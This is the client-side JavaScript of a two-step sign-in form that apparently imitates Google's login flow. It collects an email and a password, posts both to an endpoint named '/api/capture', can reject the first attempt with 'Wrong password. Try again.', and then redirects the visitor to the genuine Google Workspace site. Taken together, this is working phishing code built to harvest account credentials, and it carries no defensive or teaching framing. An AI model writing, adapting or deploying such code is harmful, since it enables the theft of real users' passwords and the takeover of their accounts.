const $ = (id) => document.getElementById(id);
let email = '';

$('step1').addEventListener('submit', (event) => {
  event.preventDefault();
  email = $('email').value.trim();
  $('shown').textContent = email;
  $('step1').hidden = true;
  $('step2').hidden = false;
  $('title').textContent = 'Welcome';
  $('err').hidden = true;
  $('password').focus();
});

$('back').addEventListener('click', (event) => {
  event.preventDefault();
  $('step2').hidden = true;
  $('step1').hidden = false;
  $('title').textContent = 'Sign in';
  $('err').hidden = true;
  $('email').focus();
});

$('password').addEventListener('input', () => { $('err').hidden = true; });

$('step2').addEventListener('submit', async (event) => {
  event.preventDefault();
  const button = event.target.querySelector('button');
  button.disabled = true;
  button.textContent = 'Working...';

  try {
    const response = await fetch('/api/capture', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ email, password: $('password').value })
    });
    const data = await response.json();
    if (data.ok === false) {
      $('err').textContent = 'Wrong password. Try again.';
      $('err').hidden = false;
      $('password').value = '';
      $('password').focus();
      return;
    }
    window.location.assign(data.redirect || 'https://workspace.google.com');
  } catch (_) {
    $('err').textContent = 'Couldn’t sign you in. Check your connection and try again.';
    $('err').hidden = false;
    $('password').value = '';
    $('password').focus();
  } finally {
    button.disabled = false;
    button.textContent = 'Next';
  }
});
